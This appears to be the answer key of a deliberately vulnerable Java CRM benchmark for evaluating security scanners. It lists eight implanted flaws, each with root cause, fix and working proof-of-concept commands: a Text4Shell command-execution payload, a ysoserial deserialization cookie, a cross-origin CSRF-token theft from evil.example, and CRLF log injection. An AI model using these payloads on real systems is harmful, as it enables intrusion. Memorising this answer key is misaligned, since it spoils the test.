# BrewBond CRM — implanted vulnerabilities (answer key)

Evaluation key for the BrewBond CRM dataset. 8 vulnerabilities, OWASP Top 10 **2021**.
Remove this file (and README.md) from the copy that is given to a scanner.

Run locally only: Java 12 (needed for V4 RCE — Nashorn is present in JDK 8–14), `mvn package`, `mvn exec:java`, `http://localhost:8080`.

| ID | OWASP 2021 | CWE | Vulnerability | Location | Severity |
|---|---|---|---|---|---|
| V1 | A04 Insecure Design | CWE-269 | First self-registered account becomes ADMIN when no admin exists | `RegisterServlet.java` `doPost` (role selection) | HIGH |
| V2 | A05 Security Misconfiguration | CWE-942 | CORS reflects any `Origin` with `Allow-Credentials: true` | `SecurityFilter.java` `doFilter` | MEDIUM |
| V3 | A05 Security Misconfiguration | CWE-526 (+CWE-200) | Unauthenticated `/status` dumps all environment variables and system properties (incl. `SHOP_ADMIN_PASSWORD`) | `StatusServlet.java`, `web.xml` context-param `diagnostics=true` | HIGH |
| V4 | A06 Vulnerable and Outdated Components | CWE-1395 / CVE-2022-42889 (Text4Shell) | `commons-text` 1.9 + `StringSubstitutor.createInterpolator()` over the search term → unauthenticated RCE | `pom.xml`; `CatalogServlet.java` `doGet` (`summary`) | CRITICAL |
| V5 | A08 Software and Data Integrity Failures | CWE-502 | Java deserialization of the `saved_cart` cookie | `CartCookie.java` `read`; called from `CartServlet.cart(HttpServletRequest)` | HIGH |
| V6 | A08 Software and Data Integrity Failures | CWE-829 / CWE-353 | Third-party script from CDN, unpinned (`@latest`), no SRI; CSP widened to the whole CDN | all JSPs `<script src=".../htmx.org@latest/...">`; `SecurityFilter.java` CSP `script-src` | MEDIUM |
| V7 | A09 Security Logging and Monitoring Failures | CWE-117 | Log injection: raw, unvalidated username written to logs | `LoginServlet.java` `doPost` (rejected/failed/success log lines) | LOW |
| V8 | A09 Security Logging and Monitoring Failures | CWE-532 | Plaintext password written to logs on registration | `RegisterServlet.java` `doPost` (`Account created` log line) | MEDIUM |

Not counted as findings in the key (scanner may still report): README claims "Registration only creates ordinary users" (contradicted by V1).

## Common PoC setup

All state-changing endpoints require the session CSRF token, so every POST PoC first takes it from a form:

```sh
BASE=http://localhost:8080
csrf() { curl -s -c jar -b jar "$BASE$1" | grep -o 'name="csrf" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"$//'; }
```

---

## V1 — First registrant becomes administrator (A04, CWE-269)

**Root cause.** `RegisterServlet.doPost` checks `SELECT 1 FROM users WHERE role = 'ADMIN'` and, if no admin exists, inserts the new account with role `ADMIN`. The app is started without `SHOP_ADMIN_*` env vars in many deployments (README treats them as optional), so the first anonymous visitor to `/register` takes over the admin panel. Bootstrap privilege is granted by a race, not by configuration.

**PoC** (fresh DB, no `SHOP_ADMIN_*` set):
```sh
rm -f jar; T=$(csrf /register)
curl -s -c jar -b jar -d "csrf=$T&username=attacker&password=attacker-pass-123" $BASE/register -o /dev/null
T=$(csrf /login)
curl -s -c jar -b jar -d "csrf=$T&username=attacker&password=attacker-pass-123" $BASE/login -o /dev/null
curl -s -b jar -o /dev/null -w '%{http_code}\n' $BASE/admin     # 200 instead of 403
```

**Fix.** Registration always inserts `USER`; admin only via env bootstrap / offline provisioning.

## V2 — Credentialed CORS with reflected origin (A05, CWE-942)

**Root cause.** `SecurityFilter` copies the request `Origin` into `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true` for every request; `OPTIONS` preflights are answered 204 for any origin. Any website can read authenticated responses (e.g. `/admin`, `/cart`), including the CSRF token embedded in forms, and then submit state-changing POSTs — this defeats the CSRF control. Exploitability in browsers depends on the session cookie being sent cross-site (Jetty 9.4 sets no `SameSite`; Chromium's Lax-by-default limits it, other browsers/old configs do not).

**PoC:**
```sh
curl -s -D - -o /dev/null -H 'Origin: https://evil.example' $BASE/ | grep -i access-control
# Access-Control-Allow-Origin: https://evil.example
# Access-Control-Allow-Credentials: true
```
Browser variant (on `https://evil.example`): `fetch('http://localhost:8080/admin',{credentials:'include'}).then(r=>r.text()).then(t=>/name="csrf" value="([^"]+)"/.exec(t)[1])` → token → cross-site POST to `/admin`.

**Fix.** Remove CORS or allow-list exact origins; never combine reflection with credentials.

## V3 — Diagnostics endpoint exposes environment (A05, CWE-526)

**Root cause.** `web.xml` enables context-param `diagnostics=true`, and the unauthenticated `StatusServlet` (`/status`) then prints `System.getenv()` and `System.getProperties()`. The admin bootstrap credentials are passed via env (`SHOP_ADMIN_USERNAME`, `SHOP_ADMIN_PASSWORD`), so they are disclosed in plaintext.

**PoC** (app started with `SHOP_ADMIN_*`):
```sh
curl -s $BASE/status | grep SHOP_ADMIN
# SHOP_ADMIN_PASSWORD=...
# SHOP_ADMIN_USERNAME=...
```
→ sign in to `/admin` with the leaked credentials.

**Fix.** `diagnostics=false` by default, require admin auth for `/status`, never print env/system properties.

## V4 — Text4Shell via catalog search (A06, CVE-2022-42889)

**Root cause.** `pom.xml` adds `org.apache.commons:commons-text:1.9` (vulnerable < 1.10.0). `CatalogServlet` builds the search summary by concatenating the user-controlled `q` into a template and evaluating it with `StringSubstitutor.createInterpolator().replace(...)`, whose default lookups include `script`, `dns` and `url`. On Java 12 the `script:javascript` lookup runs via Nashorn → unauthenticated RCE. The 80-char limit on `q` is not a barrier.

**PoC:**
```sh
curl -s -G $BASE/ --data-urlencode 'q=${script:javascript:java.lang.Runtime.getRuntime().exec("touch /tmp/pwned")}' -o /dev/null
ls -l /tmp/pwned
# harmless check without a script engine:
curl -s -G $BASE/ --data-urlencode 'q=${sys:user.name}' | grep 'result(s) for'   # prints the OS user
```

**Fix.** Upgrade to commons-text ≥ 1.10.0 and never pass user input as a template (render `search` separately; use a plain date formatter).

## V5 — Insecure deserialization of the cart cookie (A08, CWE-502)

**Root cause.** The cart is persisted in a client-side cookie `saved_cart` as Base64(Java-serialized `HashMap`). When a session has no cart, `CartServlet.cart(request)` → `CartCookie.read` runs `ObjectInputStream.readObject()` on the cookie with no signature, no type filter (`ObjectInputFilter`) and no integrity check. Any class on the classpath is instantiated; with a gadget chain this is RCE, without one it still gives DoS and data tampering (arbitrary product IDs/quantities bypassing the 1–10 limit in `CartAddServlet`).

**PoC** (no gadget needed — integrity bypass and DoS):
```sh
# 1) tampered cart: product 1, quantity 9999 (limit is 10)
cat > /tmp/Gen.java <<'EOF'
import java.io.*; import java.util.*;
public class Gen { public static void main(String[] a) throws Exception {
  HashMap<Integer,Integer> m = new HashMap<>(); m.put(1, 9999);
  ByteArrayOutputStream b = new ByteArrayOutputStream(); new ObjectOutputStream(b).writeObject(m);
  System.out.print(Base64.getUrlEncoder().withoutPadding().encodeToString(b.toByteArray())); } }
EOF
C=$(java /tmp/Gen.java)
curl -s -b "saved_cart=$C" $BASE/cart | grep -A1 'House Blend'   # quantity 9999
# 2) RCE/OOB: ysoserial URLDNS → DNS callback proves readObject() on attacker data
java -jar ysoserial.jar URLDNS http://x.<your-oob-domain> | base64 -w0 | tr '+/' '-_' | tr -d = > p
curl -s -b "saved_cart=$(cat p)" $BASE/cart -o /dev/null
```

**Fix.** Keep the cart server-side or store a simple, HMAC-signed format (e.g. `id:qty` list); if Java serialization is unavoidable, use an `ObjectInputFilter` allow-list.

## V6 — Unpinned third-party script without SRI (A08, CWE-829 / CWE-353)

**Root cause.** Every JSP loads `https://cdn.jsdelivr.net/npm/htmx.org@latest/dist/htmx.min.js` with no `integrity`/`crossorigin` attributes and a floating `@latest` version; `SecurityFilter` widens CSP `script-src` to the whole `https://cdn.jsdelivr.net` origin. A compromised/malicious package release or CDN response runs in the app origin (including `/admin`), and the CSP now also allows any other npm package served by jsDelivr (CSP bypass for script injection).

**PoC:**
```sh
curl -s $BASE/login | grep -o '<script[^>]*>'          # no integrity=, version @latest
curl -s -D - -o /dev/null $BASE/ | grep -i content-security-policy   # script-src ... https://cdn.jsdelivr.net
```
Impact demo: any `https://cdn.jsdelivr.net/npm/<attacker-package>/x.js` is accepted by the CSP.

**Fix.** Self-host or pin an exact version with `integrity="sha384-…" crossorigin="anonymous"`; restrict CSP to `'self'`.

## V7 — Log injection on sign-in (A09, CWE-117)

**Root cause.** `LoginServlet` logs `"Sign-in rejected for user '" + username + "' ..."` **before/without** sanitisation: the rejected branch is reached exactly when the username fails validation (CR/LF, any characters). Attackers forge log lines (fake successful logins, hide activity) and can poison log viewers/SIEM parsing.

**PoC:**
```sh
rm -f jar; T=$(csrf /login)
curl -s -c jar -b jar --data-urlencode "csrf=$T" \
  --data-urlencode $'username=x\' from 10.0.0.1\nINFO: User \'admin\' signed in from 10.0.0.5\n' \
  --data-urlencode 'password=whatever-pass-123' $BASE/login -o /dev/null
# server log now contains a forged "INFO: User 'admin' signed in ..." line
```

**Fix.** Log only validated/normalised usernames, or encode CR/LF and control characters; use structured logging.

## V8 — Plaintext password in logs (A09, CWE-532)

**Root cause.** `RegisterServlet` logs `Account created: username=… role=… password=<plaintext>` for every registration. Anyone with log access (ops, log aggregation, backups) obtains working credentials, and users reuse passwords.

**PoC:**
```sh
rm -f jar; T=$(csrf /register)
curl -s -c jar -b jar -d "csrf=$T&username=alice1&password=alice-secret-123" $BASE/register -o /dev/null
# server console/log:  INFO: Account created: username=alice1 role=USER password=alice-secret-123
```

**Fix.** Never log secrets; log only the event and user id.
